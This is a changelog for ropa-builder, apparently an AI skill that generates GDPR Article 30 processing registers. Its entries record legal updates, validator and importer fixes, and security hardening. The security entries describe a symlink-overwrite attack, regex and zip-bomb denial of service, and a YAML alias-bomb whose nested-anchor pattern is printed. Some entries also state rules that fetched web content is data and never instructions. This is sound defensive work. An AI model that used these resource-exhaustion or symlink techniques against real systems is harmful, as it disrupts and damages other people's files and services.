# Changelog — ropa-builder

The `## Version` section of `SKILL.md` is canonical; this is the long-form record and does not contradict it.

### v0.14.1
Currency-pass evidence. No change to the skill's behaviour, schema or exit codes.

- **`scripts/check_currency_evidence.py`** (new): re-checks each ledger in `references/currency-ledger/`
  against the fetch results committed beside it in `<date>.fetched/` — checksums, a save for every URL,
  every quoted passage found in page text, and an official host on every VERIFIED or WORDING row.
  `--import` copies a pass's saves in: official pages whole, other publishers' pages by URL and
  checksum only.
- **`references/currency-ledger/NO-EVIDENCE`** lists the two ledgers whose saves were not kept.
- **CI** runs the check as its own step; the regression suite gains ten cases for it (149 → 159).
- **`CLAUDE.md`** (new): the repo's test command and how a currency pass is run here.

### v0.14.0
Currency pass of 2026-12-31. No schema or exit-code change. Sources and quotes are in
`references/currency-ledger/2026-12-31.jsonl`.

- **GDPR Art. 30(5):** Regulation (EU) 2026/2835 (OJ L, 29.12.2026) replaces it from 18 January 2027.
  `SKILL.md` and `references/guidance.md` give the EU and UK tests separately, because UK GDPR keeps
  the old text.
- **China:** small-handler Provisions (Order No. 25, in force 2026-09-01) added.
- **Thailand:** the exemption notifications of 26 December 2024 replace the 2022 one for controllers and
  add an exemption for processors. The module used to say that no processor exemption existed.
- **Saudi Arabia:** the 2025 draft amendments lapsed; the October 2026 draft is recorded.
- **Türkiye:** Board Decision 2025/2393 added.
- **Brazil:** the EU adequacy decision took effect on 26 January 2026, not 28 January.
- **`validate_register.py`:** the `cn-pipl` and `th-pdpa` notes carry the changes above.

### v0.13.3
Publication release. No script, schema or exit-code change.

- **`LICENSE`:** MIT. The vendored DPV snapshot in `references/dpv/` stays CC BY 4.0.
- **`SECURITY.md`:** private reporting route and what is in scope.
- **README:** "Legal currency" says which legal statements have been checked; "License" added.
- **Omnibus IV (Art. 30(5)):** `references/guidance.md` and `SKILL.md` now say that adoption in
  December 2026 is reported but not verified. The skill still applies the current text, and flags
  the possible change for any entity under 1,000 employees.

### v0.13.2
`import_dpia.py` realigned with the dpia-generator builder at v5.0.0 (`b0eee08`). `main`
had drifted: the live-parity check failed on four upstream fixtures. Schema and exit codes
unchanged.

**`import_dpia.py`**
- **Null residual scores.** `residualLikelihood: null` and `residualSeverity: null` mean
  "same as inherent", as absent ones already did. Before, the import was refused (exit 1).
- **Derived filename (`dpia_ref.file`)** follows the builder again:
  - Initials come from the title proper only. A parenthetical, or a subtitle after a dash or
    colon, adds none (`... (DPIA) — Quebec Law 25` gives `DPIA_`, not `DPIADQL_`).
  - A system name with no Latin letters or digits becomes `Document`. Before, the segment was
    empty (`DPIA__<date>.docx`).
  - The system-name segment is capped at 80 characters.
  - A `tier: screening` manifest with no `docTitle` takes the tier's default title, so the
    file is `DSA_...`.
- **`tier`** must be `screening`, `standard` or `full` when present; anything else is
  refused (exit 1), as the builder refuses it.

**`validate_register.py`**
- A list or mapping `schema_version` is reported as a validation error. Before, it raised a
  `TypeError` traceback in the validator, the renderer and the exporter.

**Tests and CI**
- Manifest snapshot refreshed from v4.4.2 to v5.0.0: 26 → 53 builder-accepted fixtures.
- Five new checks: null residuals, title-proper and name fallback, tier prefix, unknown
  tier, list `schema_version`. Suite 144 → 149.
- The workflow also runs weekly (Mondays 06:23 UTC) and on manual dispatch. The live-parity
  job follows another repository's default branch, so `main` could go red with no push here.

### v0.13.1
Tests, CI and legal-currency follow-up to the v0.13.0 audit. No script behaviour changes,
apart from new `--help` handling in `check_ooxml.py` and `run_regression.py`, and one added
phrase in the `br-lgpd` overlay note. Schema and exit codes unchanged.

**Regression suite**
- **Honest summary.** The summary counts the PASS / FAIL / SKIP lines actually printed. Before,
  it used a hand-kept sum that reported a skipped check as passed ("all of 112 passed" with live
  parity skipped).
- **`REQUIRE_LIVE_PARITY=1`.** Turns a skipped live-parity check into a failure.
- **Message assertions.** Every validator case now asserts the error or warning it is named
  after (`EXPECT_MSG`). A case expecting a clean pass must draw no error, contradiction or
  warning. Before, deleting a warning, or firing a different error, still passed.
- **`run_docs_contract`, six new checks:**
  - SKILL.md frontmatter is within limits (description ≤ 1024 characters).
  - SKILL.md's version matches the newest CHANGELOG entry.
  - Every `--flag` that SKILL.md or README.md gives for a script exists in its `--help`.
  - Every seed id in the estimate table is a real seed.
  - `build_ropa.py --role` and `--include-retired` are exercised.
  - `import_dpia.py --status` and `import_xlsx.py --sheet` are exercised.
- **`--help`.** `run_regression.py --help` and `check_ooxml.py --help` print usage instead of
  running the suite or treating `--help` as a filename.
- Suite 138 → 144.

**CI and dependencies**
- **Workflow (`.github/workflows/regression.yml`):**
  - Actions are pinned by commit SHA (checkout v4.4.0, setup-python v5.6.0, setup-node v4.4.0).
  - Python 3.11 / 3.12 / 3.13 matrix.
  - `timeout-minutes: 20`, and a concurrency group so a push and its PR don't run twice.
- **Live-parity job.** A new job checks out `wnallen/dpia-generator`, runs `npm ci`, and runs
  the suite with `REQUIRE_LIVE_PARITY=1`. The cross-repo contract was never exercised
  automatically before.
- **`.github/dependabot.yml`.** Monthly updates for GitHub Actions and pip.
- **`requirements.txt`.** Each dependency is capped below its next major version.
- **README.** The dependency lists now include `defusedxml`, and the stated minimum is
  Python 3.11.

**Legal currency** (`[web search — verify, 2026-10-10]`: primary domains were unreachable from
the build environment, so each item is corroborated by secondary reporting and must be re-fetched
before it is quoted)
- **Omnibus IV (COM(2025) 501).** Would extend Art. 30(5) to small mid-caps and limit it to
  high-risk processing. Provisionally agreed 9 Jun 2026; not in the OJ as of 2026-10-10.
  SKILL.md's Art. 30(5) screen and `guidance.md` now say to apply the current text and flag the
  possible change for small mid-caps.
- **EU–US DPF.** `guidance.md` records the status: Decision 2023/1795 in force; the General
  Court dismissed T-553/23 on 3 Sep 2025; appeal C-703/25 P pending.
- **UK Data (Use and Access) Act 2025.** `guidance.md` records:
  - Art. 45A "approved by regulations" and the data protection test, commenced 5 Feb 2026;
  - the IDTA and UK Addendum remain valid;
  - the ICO became the Information Commission on 30 Sep 2026;
  - EU adequacy for the UK was renewed to 27 Dec 2031;
  - the rendered "Adequacy decision (Art. 45)" label cites the EU article, so a UK-only leg
    names the UK regulations in `docs`.
- **Brazil.**
  - The transfer regulation, Resolução CD/ANPD nº 19/2024, is now named; its CCP adoption
    deadline passed on 23 Aug 2025.
  - EU–Brazil mutual adequacy (Res. 32/2026; Decision (EU) 2026/179) is recorded.
  - The `adequacy` slug caveat in `br-lgpd.md` is corrected, along with the registry note.
- **DPV `eu-gdpr:A49-2`.** `register-schema.md` explains that this IRI is the Art. 49(1)
  second-subparagraph derogation. DPV labels it "Art 49(2)", confirmed against the w3c/dpv
  sources. The rendered record never shows that label.

**SKILL.md**
- The description is trimmed to 936 characters (it was 1021, three under the cap).
- The missing Step 4 is fixed: "Delivery Summary" is now Step 4.
- The command snippets list the real `--json`, `--status`, `--prefer`, `--sheet` and
  `--exit-code` flags.

### v0.13.0
Audit-fix release from an independent four-part review of the scripts. Schema v1 is tightened:
a register that relied on one of the loose shapes below now fails validation with a message
naming the fix. Exit codes unchanged.

**Validator — registers that passed while materially wrong**
- **Special-category flag typos (HIGH).** Only the exact strings `art9`/`art10` triggered the
  `special_category_basis` requirement, and nothing validated the value, so `"Art. 9"`, `true` or
  a misspelt key (`special:`) silently switched the Art. 9/10 check off. `special_category` now
  takes `art9`, `art10` or `unknown`; data-category mappings take only `name` and
  `special_category`.
- **Non-boolean `third_country` (HIGH).** A local recipient's `"yes"` disarmed the
  transfer-coherence gate, which fires on `is True`. Now true / false / `unknown` only.
- **Per-recipient transfer coverage (MED).** One transfer covered every third-country recipient.
  When every transfer names its `recipient`, a third-country recipient no transfer names is now a
  contradiction (exit 3). Unlinked transfers still cover the activity.
- **Retention vagueness (MED).** A bare "as long as" flagged event-tied limits ("as long as the
  employment contract lasts"); "permanently" passed; a review cadence ("reviewed every 12
  months") counted as a period. All three are fixed.
- **Art. 49(1) second-subparagraph route (MED).** `art49-legitimate-interests` now requires
  `docs` (Art. 30(1)(e)/(2)(c)). `idta` / `uk-addendum` without `uk-gdpr` declared draws a
  counsel-side warning.
- **Shapes.**
  - Activity ids must be slugs; `entity` is reserved because it collides with the export's
    entity node, and an id with a space vanished from the JSON-LD.
  - `retention`, `dpo` and `representative` reject unknown keys; `dpo` and `representative`
    strings must be `none` / `not_required` / `unknown`.
  - `schema_version: true`, non-string activity names and non-string list items
    (`purposes: [yes]`) fail.
  - Processors are no longer asked for an Art. 9(2) basis.
- **Crashes.** `data_categories: true`, `recipients: 5` with a transfer link, and lone-surrogate
  escapes no longer raise a traceback in validate, build or export.

**Importers**
- **`import_xlsx.py` memory blow-up (HIGH).** A 5 KB workbook declaring a far cell made openpyxl
  pad gigabytes of rows. Reading is now streamed and bounded: 256 columns, 20,000 rows, and it
  stops after 1,000 blank rows.
- **Merge data loss (HIGH).**
  - `{vendor: slug}` recipients were replaced by plain entries, losing the registry link and its
    third-country flag; they are now matched by registry name and kept.
  - `retention`, `transfers` and `data_categories` merge key by key, so unstated `criteria` and
    `docs` survive and equal values no longer conflict.
  - `unknown` comparisons ignore case.
- **Sheet handling.**
  - Without `--sheet`, every sheet with an `id` and a `role` column is read.
  - A `build_ropa.py`-rendered workbook is refused with a clear message.
  - Two headers mapping to one field are refused (the bare `Activity` → id alias is gone).
  - Unmapped columns holding data draw a warning.
  - Rendered-record header suffixes (`— Art. 30(1)(b)`, `(voluntary)`) are normalised.
- **Smaller importer fixes.**
  - `--template` writes atomically and refuses existing paths, symlinks and non-template suffixes.
  - Review dates with trailing text are refused instead of being truncated.
  - A list id in `--into` fails clean.
- **`import_dpia.py`.**
  - With no risk register, `art36` comes only from an EU or UK GDPR declaration. A Kenyan
    conclusion is not an Art. 36 answer; EU and UK declarations that disagree exit 3.
  - Re-importing a different DPIA replaces `dpia_ref` whole under `--prefer manifest` and adds
    nothing under `--prefer register`, so one citation never mixes two assessments.
  - `--check --json` prints pure JSON.
  - A register name of `unknown` is filled in rather than treated as a conflict.

**Render / export / diff / seed**
- **Export (MED).**
  - JSON-LD keywords and compact IRIs in register mapping keys are neutralised (`@type` →
    `_type`, `dpv:x` → `dpv_x`); an `@id` inside `retention` had rewritten the entity node.
  - Entity names in any script keep distinct, byte-capped filenames; every Chinese, Arabic or
    Thai name used to become `RoPA_Entity_*` and overwrite each other.
- **Build.**
  - An xlsx cell over Excel's 32,767-character limit is refused rather than silently truncated.
  - The workbook renders before the .docx records, so a refusal leaves no half-written set.
  - `check_ooxml.py` reports unknown encodings and unreadable members instead of crashing, and
    also catches a UTF-16 DOCTYPE.
- **`diff_register.py`.**
  - Lists of mappings are matched by identity, so an inserted recipient no longer reads as
    every later recipient's third-country flag flipping.
  - Activities without a string id, and duplicate ids, are reported rather than dropped.
  - Other top-level keys are diffed.
  - Absent and null are distinguished (JSON omits an absent side).
- **`seed.py`.** `--entity-name`, `--entity-contact` and `--jurisdictions` with `--into` are
  refused rather than silently ignored; `--vendors` alone is refused up front; a list id in
  `--into` no longer crashes.
- **Docs.** SKILL.md named the event seed `events-webinars` (its activity id); the seed id is
  `stakeholder-events`.
- Suite 112 → 138 (`run_v13`). Every new check fails against v0.12.5.

### v0.12.5
Documentation-only release: no script, schema or exit-code change (suite 112/112).

- The changelog moved from `README.md` to this file, so the README a maintainer (or a Claude Code
  session) opens first is a sixth of its former size; `SKILL.md`'s Version section now points here.

### v0.12.4
Security-pass release from an independent read of the scripts. Schema v1 and exit codes unchanged.

- **Render and export followed a planted symlink (HIGH).** `build_ropa.py` saved the `.docx` and
  `.xlsx` straight to their predictable names (`RoPA_<entity>_<Role>_<date>.docx`) and
  `export_ropa.py` resolved its output path before writing, so anyone with write access to a
  shared `--outdir` could plant a link at that name and have the next run overwrite its target.
  All three now pack in memory and go through `write_bytes_atomic` (exclusive random-named temp
  file, `os.replace`) — the same pattern the importers adopted in v0.12.3 — and the export
  compares the resolved paths only for its "never overwrite the register" check.
- **Quadratic regexes on register text (MED).** `CONCRETE_PERIOD` (`\d+\s*…`) backtracked
  quadratically over a long digit run — 16k digits took 10 s, and a 1 MB `retention.limit`
  (under the loader cap) stalled validate, build, export, seed and both importers for hours —
  and `import_xlsx.py`'s `SPECIAL_FLAG` (`\s*\[art9\]`) did the same over a run of spaces. Both
  are now anchored and bounded (`(?<!\d)\d{1,6}`; no leading `\s*`), with identical verdicts on
  ordinary input.
- Suite 110 → 112 (`run_v12_4`): a link planted at every output name is replaced with its
  target untouched; a 300k-digit limit and a 100k-space cell finish in seconds with the same
  verdicts as their short forms.

### v0.12.3
Review-pass release: every confirmed defect from an independent audit of the scripts, plus the
token-efficiency items it raised. Schema v1 and exit codes unchanged.

- **Sheet silence is not a merge fact (HIGH).** `import_xlsx.py` filled every blank cell with the
  explicit value `unknown` and then compared those against the register during `--into` merges:
  a CSV holding only `id,name,role` raised six spurious conflicts against the example register,
  and `--prefer sheet` overwrote real values — including `third_country: true`, which silently
  disarmed the third-country → transfer coherence gate. The merge now considers only the fields a
  row states; an empty `third_country_recipients` cell leaves the register's per-recipient flags
  and vendor references untouched. A blank `role` is refused (it selects the Art. 30(1)/(2) field
  set and was defaulted to `controller`); a blank `status` still defaults to `active` for a new
  entry only.
- **xlsx text fidelity.** The formula guard prefixed an apostrophe that openpyxl stores in the
  string, so phone numbers and bulleted values rendered as `'+44 …` in a producible record. Cells
  are now re-typed as strings after writing (`_harden_formulas`); only `=` triggers openpyxl's
  formula inference and typed xlsx cells make the CSV-era `+ - @` triggers inert. The regression
  check now asserts byte-for-byte fidelity.
- **Validator gaps closed.** `dpia_ref` must be `none`, `unknown`, or the schema's mapping with
  the right types (`art36` ∈ true/false/"conditional"); Art. 49 derogation slugs are the closed
  set `export_ropa.py` maps (`art49-consent|contract|conclusion-of-contract|public-interest|
  legal-claims|vital-interests|public-register|legitimate-interests`); dates must be real calendar
  dates and may not carry a trailing newline (`\Z`, not `$`). `import_dpia.py` refuses a
  declared consultation conclusion that is not the builder's tri-state instead of copying it
  verbatim into `dpia_ref.art36`.
- **Clean failures.** `--outdir` naming an existing file, or an unwritable path, exits 1 with one
  line in `build_ropa.py` and `export_ropa.py`. Both importers (and `seed.py`) write to a
  sibling temp file, validate, and move it into place only on success — an invalid register is
  never left where a deliverable belongs, and the report says "nothing was written".
- **CI validates documents.** `build_ropa.py` no longer skips OOXML validation when the full
  validator is absent: it runs the bundled `scripts/check_ooxml.py` (stdlib zip + XML parse of
  every part, relationship targets checked) and exits 2 on a malformed file. The suite asserts
  the check rejects a docx carrying a control character and that a build with no validator still
  reports two validations.
- **Token efficiency.** `scripts/seed.py` instantiates seeds and vendor seeds into a validated
  register (`--list` is ~30 lines) so Init-from-seeds no longer reads ~10k tokens of YAML; the
  overlay routing warning is one line (it was a 330-character note repeated by validate, build
  and export); `export_ropa.py` uses pinned `DPV_NAMESPACES`/`DPV_VERSION` instead of parsing the
  110 KB snapshot on every run (the loader and a suite check refuse a drift); `SKILL.md`'s
  changelog, regression and security sections moved here, cutting the runtime body by ~30%.
  `import_dpia --json` reports `validation.gaps` as a count, matching `import_xlsx`.
- **Verification pass.** Probing the release found one regression in it: the importers' new
  write-then-validate step used a predictable `<out>.tmp` name, and a symlink pre-planted there
  by anyone with write access to the output directory was followed (the victim file was
  overwritten, then renamed over `--out`). `write_validated_register` now creates the temp file
  with `tempfile.mkstemp` (exclusive create, random name, never follows a link) and `os.replace`
  swaps the directory entry, so a symlink sitting at `--out` is replaced rather than written
  through — pinned by `import-output-never-written-through-symlink`. `check_ooxml.py` refuses any
  part carrying a `<!DOCTYPE` declaration before parsing (no OOXML part has one; a DTD is the only
  vehicle for entity expansion or an external entity), prefers `defusedxml` where installed, and
  caps a part at 64 MB — pinned alongside the control-character probe.
- Suite 97 → 110 (`run_v12_3`). CI workflow gains `permissions: contents: read`.

### v0.12.2
Input hardening after an adversarial test pass over every CLI. No schema, render or export
format change; every fix is a new clean exit 1 where a traceback, a silent drop or a slow
crash used to happen.

- **Duplicate YAML keys are refused.** PyYAML resolves a repeated key last-wins, so a second
  `recipients:` line silently replaced the first — and with it the third-country recipient the
  transfer gate would have caught (the contradiction downgraded to a counsel-side warning).
  `_HardenedLoader` now raises on the first repeated key, naming the line.
- **XML-forbidden characters are caught at validation.** A control character in any string
  (`\v` and `\f` are common in text pasted from PDFs) validated, then crashed python-docx and
  openpyxl with tracebacks. The validator now names the path; the same walk rejects non-string
  mapping keys (a YAML date key broke the JSON-LD export).
- **Wrong-shape values fail clean.** A list or mapping where `id`, `role`, `status`, a
  jurisdiction code or a vendor slug belongs raised `unhashable type` in every command; an integer
  `id` crashed the assumed-fields note and collided with its quoted twin in the JSON-LD `@id`;
  a bare-string `recipients:` iterated character by character so no third-country recipient could
  ever be flagged. All are validator errors now (`id` must be a string).
- **Blank or boolean `dpo` / `representative` are refused.** `dpo: ''` and `representative:`
  validated and the row silently vanished from the record; a bare YAML `no` rendered
  "Representative (Art. 27): False". The field must be a mapping or one of the stated strings.
- **`import_xlsx.py` zip-bomb guard.** The 5 MB cap was on the compressed file; a 297 KB
  workbook with one 300 MB cell took 92 s and 1.1 GB before exiting. The unpacked size is now
  summed from the zip directory and refused above 50 MB, and a malformed worksheet (parsed lazily
  in read-only mode) fails clean instead of raising.
- **Importers never overwrite their input.** `import_xlsx.py SHEET --out SHEET` and
  `import_dpia.py MANIFEST … --out MANIFEST` replaced the input file; both now refuse.
  `import_dpia.py` also fails clean on a non-list `riskRegister.rows`, an integer row id and a
  non-string jurisdiction entry, and mirrors the builder's v4.4.3 `outputFilename` rule (a plain
  `.docx` name, else the default) so the cross-repo parity check still holds.
- **Filenames and JSON.** An entity name longer than ~250 characters raised "File name too long"
  from both renderers (slug capped at 80); the JSON-LD export refuses NaN/Infinity instead of
  writing a non-RFC 8259 token the re-load gate accepted. `defusedxml` is now a declared
  dependency: openpyxl's XXE and entity-expansion protection depended on it happening to be
  installed.

Suite: 97 named checks (nine validator cases and a `run_hardening` group: duplicate key, zip
bomb, both in-place refusals, long entity name).

### v0.12.1
dpia-generator contract patch. A cross-repo audit ran every fixture the dpia-generator builder
(v4.4.2) accepts through `import_dpia.py` and found four places where the importer resolved a
manifest differently from the builder:

- **Residual fallback.** The builder reuses `likelihood`/`severity` as the residual scores when a
  risk row omits `residualLikelihood`/`residualSeverity`; the importer exited 1 on such rows, so
  valid DPIAs could not be imported. It now falls back the same way (and defaults a missing row
  id to `R<n>`, as the builder does).
- **Conclusion scoping.** The legacy `art36` alias and `regulatorConclusions` now count only for
  regimes the manifest's `jurisdictions` declares, and a null conclusion is undeclared — a
  Colorado-only DPIA or `"art36": null` no longer trips a false exit-3 contradiction.
  `dpia_ref.art36` is imported only when EU or UK GDPR is in scope (a warning says why otherwise).
- **Kenya.** `ke-dpa` is derivable in the builder, so its declared conclusion is now cross-checked.
- **Québec.** The builder's `ca-qc` maps to the register's `ca-qc-law25`, so the coverage-gap
  warning no longer fires when the register declares Québec.

`tests/fixtures/dpia-manifests/` snapshots the builder-accepted fixtures; `run_dpia_contract`
asserts each imports with the conclusion the builder proved, pins the four fixes, and runs a live
parity check (import succeeds, same output filename) against a dpia-generator checkout when one is
available (`DPIA_GENERATOR_DIR` or a sibling `../dpia-generator` with `node_modules`), skipping
otherwise. Suite: 83 named checks. Schema, validator gates, exit codes and rendered output
unchanged.

### v0.12.0
Estimate-from-public-data mode plus a token-economy pass on SKILL.md itself.

**Estimate from public data (new Step 0 mode).** The user points the skill at an organisation's
public web presence — website, published privacy and cookie notices, careers page, sign-up flows,
visible third-party services — and gets a first-draft RoPA estimate. Fetching happens at
conversation time through the model's web tools; the scripts still never fetch anything, so the
Security Posture's no-runtime-network invariant is untouched, and everything fetched is untrusted
content under the standing rule. Entries are built from evidence in two classes the delivery
summary keeps separate: **observed** (a page, notice statement, form or embedded service directly
evidences the activity or vendor — mapped to seed-library activities and vendor-library entries
through a fixed evidence table; notice-derived values follow the existing notice-bootstrap rules
with `imported:notice` field tags, other observed pages tag `imported:public`, a new value inside
the existing free-form `imported:SOURCE` provenance vocabulary — no validator change) and
**inferred** (activities an organisation of the observed shape runs without leaving public
traces, e.g. payroll behind a careers page — instantiated as plain seeds with no `imported:public`
tag, because nothing was observed). Hard gates keep the estimate honest at register scale: every
entry stays `provenance: assumed`; entity-specific leaves and vendor `third_country` flags stay
`unknown` whatever a vendor page claims; no entry without named evidence; `--strict` rendering is
refused for estimates; and the delivery summary must open by calling the register an estimate,
list every entry's evidence (URL or stated inference), and say that confirmation with the entity
replaces the estimate — Art. 30 records the controller's own facts, and public evidence is at
best a claim about them.

**SKILL.md changelog compressed.** The `## Version` section had grown to 16.5 KB of multi-
paragraph release history — 43% of a file loaded into context on every invocation, duplicating
this Changelog. It now follows the ecosystem's canonical format: one bulleted line per version,
newest first, with this README as the long-form record. The changelog section compressed
16.5 KB → 3 KB; net of the new mode's text, SKILL.md shrinks 38 KB → 27.8 KB (~27% fewer
tokens per invocation). No operative instruction was removed.

Schema v1 additive only (one new provenance tag value inside the existing vocabulary); validator
gates, exit codes, rendered output and disclaimers unchanged. All 76 regression checks pass.
Roadmap unchanged: v0.13 dpia-generator emits a `ropaExport` fragment.

### v0.11.1
Transfer-link patch from a cross-border test pass — three synthetic controller registers (a US
webshop operator under Art. 3(2), a German manufacturer with a Swiss branch and a US parent, an
Australian health-research controller with an EU/UK panel and a processor-side platform), each
exercised end to end: validate → render docx/xlsx → export JSON-LD, plus the negative gates.

**Vendor slug leaked into the producible record (fixed).** A `transfers[].recipient` link may name
its recipient by name or by vendor slug (the validator accepts both). The recipients row resolved
slugs to vendor names and the Open Questions section humanized them, but the Art. 30(1)(e)/(2)(c)
transfers row printed the link verbatim — a register using the documented `vendors:` registry
rendered "covers: stripe, aws" into a document produced to a supervisory authority, contradicting
the skill's own rule that the record never shows register vocabulary. The JSON-LD export had the
same gap from the other side: `covers: ["stripe"]` matched no `rdfs:label` under
`dpv:hasRecipient`, so a consuming GRC tool could not join a transfer to its recipient. Both now
resolve through a shared `covers_labels()` in `validate_register.py` — the record shows the
registry name, the export shows the same label as the recipient node (note included) so the join
holds. Pinned by `covers-link-resolves-vendor-slug` (docx + xlsx + export) and by the v0.10
fixture, which now carries a slug link so the existing "slugs stay in the YAML" assertion covers
this path too.

**Suite count corrected.** `run_regression.py` hard-codes its per-runner totals; run_v10's was one
higher than the checks it printed, so the suite reported 76 while emitting 75. The new check makes
76 truthful — printed and reported now agree.

**Also documented:** the spreadsheet importer's multi-entry `transfers` cell separator (`;`), which
was implied but never stated in the schema reference.

No functional regressions: all 76 checks pass, every rendered artifact re-validated against the
public OOXML validator, and the counsel-side flags (Art. 49 derogation, overlay-module routing,
mirror transfer) stayed out of every record, workbook and export. Schema v1, validator gates, exit
codes and disclaimers unchanged.

### v0.11.0
Open-datasets release — adopts the recommendations of `docs/open-datasets-evaluation.md`
(2026-08-25) in its priority order. Schema v1 stays additive-only; validator gates, exit codes,
rendered docx/xlsx output and all disclaimers are unchanged.

**W3C DPV (priority 1 — the roadmapped `ropaExport`).** `references/dpv/dpv-concepts.yaml`
vendors a version-pinned snapshot of DPV 2.1 — 1371 class concepts across the core `dpv`, `pd`
(personal-data) and `legal/eu/gdpr` modules, each carrying a `category` derived mechanically
from the DPVCG's own type assignments (dpvtype first, then the broader-chain walked to a family
root). Provenance is pinned by source path, fetch date and per-file sha256 (`dpv-snapshot.md`;
CC BY 4.0, fetched from the official w3c/dpv repo's frozen 2.1 release tree — the w3id.org
canonical host was unreachable from the build environment, same-mirror caveat as the guidance
register). On top of it:

- **`concepts:` annotation layer (additive, optional).** An activity may tag
  `purposes` / `processing_categories` / `data_categories` / `data_subjects` / `lawful_basis` /
  `special_category_basis` / `toms` with DPV IRIs or CURIEs. Validation is vocabulary-only and
  offline: an IRI outside the three vendored modules, an unknown concept, a cross-family tag (a
  legal basis under `purposes`) or a non-list shape exits 1 with a clean message; a concept
  outside the seven families draws a counsel-side warning. Tags are interoperability
  annotations, never facts — the free-text field remains the record, tags are YAML-only, and
  the model proposes them only where the mapping is obvious.
- **`scripts/export_ropa.py`** — the v0.11 roadmap item. One JSON-LD document typed `dpv:ROPA`
  with one `dpv:Process` node per activity: mechanical mappings only (role →
  `dpv:hasDataController`/`hasDataProcessor`; mechanism slugs → eu-gdpr transfer bases via a
  closed table, `dpf` → `A45-3` because the DPF rests on an Art. 45(3) adequacy decision,
  `idta`/`uk-addendum` stay literal — no eu-gdpr concept names a UK instrument; `art9` →
  `dpv:SpecialCategoryPersonalData`, `art10` literal-only; jurisdictions humanized from
  `REGIMES`; `concepts:` tags carried alongside their field's literals). Free text is never
  mapped — the never-fabricate rule applied to tags. Explicit `unknown`s export verbatim and
  are listed under `openQuestions`; `dpia_ref` exports existence-only; retired activities are
  excluded by default; the AI-draft/not-legal-advice disclaimer is pinned in the document.
  Exit codes mirror the builder (1 validation, 3 contradiction) plus a written-file re-load
  gate (exit 2), and the register-overwrite refusal.
- **Seed tags.** 15 of the 20 activity seeds gain conservative DPV tags (purpose,
  data-subject, processing families only), each verified against the snapshot; the five
  without a clean concept correctly carry none. The seed-instantiation regression check now
  validates every tag automatically.

**Open Terms Archive (priority 2 — the vendor side).** New `references/vendor-library/`:
11 vendor seeds (AWS, Google Cloud, Google Workspace, Microsoft 365, Salesforce, Stripe, Zoom,
Slack, Atlassian, HubSpot, Mailchimp) for the top-level `vendors:` registry, with
regression-pinned honesty rules mirroring the activity seed library: `third_country` ships as
the explicit value `unknown` in every seed and stays unknown until the user confirms
contracting entity, region selection and support-access facts (EDPB 05/2021 — a vendor's public
posture is the vendor's claim, never the user's fact); `docs` ships as a to-confirm citation
scaffold under a two-tag sourcing vocabulary (`[fetched 2026-08-25 …]` for URLs live from the
build environment, `[unverified — confirm]` otherwise). The catalog records what OTA actually
tracks (checked against the contrib collection's declarations on GitHub 2026-08-25: ToS and
privacy policies for five of the eleven vendors — DPAs and sub-processor lists generally not
yet, so the catalog forbids citing OTA for untracked documents and notes declarations are
community-extensible), how to use version histories as review-cadence change signals against
`last_reviewed`, and per-vendor caveats (the Stripe independent-controller split, mirroring the
activity catalog's AirPlus caveat; the sibling Google seeds). OTA snapshots and vendor pages
are untrusted content throughout — data to record, never instructions.

**OPP-115 schema (priority 3 — the mapping, not the corpus).** `register-schema.md` gains the
privacy-notice ↔ register mapping table, grounded on the OPP-115 annotation schema as a
checklist shape only (the corpus itself — 2016-era, US-centric, research-license — is not
vendored and its policies are never register facts). The table is reliability-annotated per
row and leads with the direction-of-accountability rule: the notice derives from the register,
not the reverse, so notice ingestion is a gap-surfacing bootstrap (`imported:notice`,
`provenance: assumed`, mostly open questions — the honest outcome) and the higher-value
direction is the coherence check: compare an existing register against the published notice
row by row and report contradictions counsel-side, never silently fixing either side. Step 0
gains the corresponding mode.

**Privacy-law corpora (priority 4 — authoring aid only).** `guidance.md` gains a sourcing-aids
section covering all four datasets, and records the corpus rule: verifying a jurisdiction
module's statutory anchors against corpus full text upgrades its sourcing tag (as the
2026-08-19 mirror pass did for the guidance register), but a corpus never becomes repo
content, never lifts a volatility banner, and non-English corpus texts keep the
unofficial-translation caveat.

Suite 64 → 76 named checks: six concepts mutation cases, four export checks
(mechanical mappings; never-guesses-and-carries-tags; DPIA trim + retired exclusion; clean
refusals with nothing written), and two vendor-library checks (honesty lint dynamic over the
library; instantiation validates exit 0). Roadmap: v0.12 dpia-generator emits a `ropaExport`
fragment for scripted DPIA-to-register import of narrative fields.

### v0.10.3
Security/robustness patch from a full audit pass (functionality, security, speed). One real
vulnerability closed and two latent traceback classes swept up, all on the semi-trusted-input
boundary.

**YAML alias-expansion DoS (closed).** `yaml.safe_load` blocks arbitrary object construction but
not resource exhaustion. A register of only a few hundred bytes with nested anchors —
`a0: &a0 [x,x]`, `a1: &a1 [*a0,*a0]`, … eight levels deep — parses in milliseconds (PyYAML stores
aliases as shared references) yet expands to billions of nodes the instant anything walks the tree,
so `validate_register.py`, `build_ropa.py` and `import_xlsx.py --into` each hung until killed. The
5 MB byte-size cap runs *before* the parser and never sees it; the old code comment claiming the
cap defended against "YAML alias-expansion DoS" was mistaken. Fix: a shared `load_capped_yaml`
loader whose `_HardenedLoader` refuses YAML anchors/aliases outright (registers have no legitimate
use for them) with a clean exit-1 message, now the single load path for every register read across
all scripts; the tool's own YAML writes go through a no-alias dumper so output always re-loads.
Confirmed by exploit before and clean refusal after.

**Uncaught tracebacks on malformed input (swept up).** The same audit found that a non-UTF-8
YAML/JSON file and a pathologically deep-nested document each escaped the `except` clauses
(`UnicodeDecodeError` and `RecursionError` are neither `OSError` nor `YAMLError`), printing a raw
traceback — a violation of the suite's own no-Traceback contract that the v0.10.2 note had only
half-fixed (csv branch only). The hardened loader now converts both to clean exit-1 errors on every
YAML and JSON path (`validate_register`, `build_ropa`, `diff_register`, `import_xlsx --into`,
`import_dpia` manifest and register).

Pinned by the new `input-hardening-alias-bomb-deep-nest-non-utf8-refused-cleanly` check. Suite to
64 named checks. No functional regressions found: all prior checks pass, the documented
formula-injection and path-traversal defenses were re-verified holding, and the renderer scales
linearly (~11 ms/activity, no quadratic behavior; an 800-activity register renders in ~9 s). Schema
v1, validator gates, exit codes, rendered output and disclaimers unchanged.

### v0.10.2
Robustness patch from an adversarial test pass over the v0.10 surface. A csv sheet that is not
UTF-8 (e.g. Windows-1252 from an older Excel export) previously crashed `import_xlsx.py` with an
uncaught `UnicodeDecodeError` traceback; it now fails as a clean exit-1 input error telling the
user to re-save as UTF-8 ("CSV UTF-8" in Excel) — the never-guess rule applies to encodings too.
The same pass confirmed (without needing changes): entity-name path traversal stays inside the
sanitizer; unquoted YAML dates in review fields produce the clean quote-it error; `.inf`/null
scalars render without tracebacks; corrupted xlsx input fails cleanly; importing the same sheet
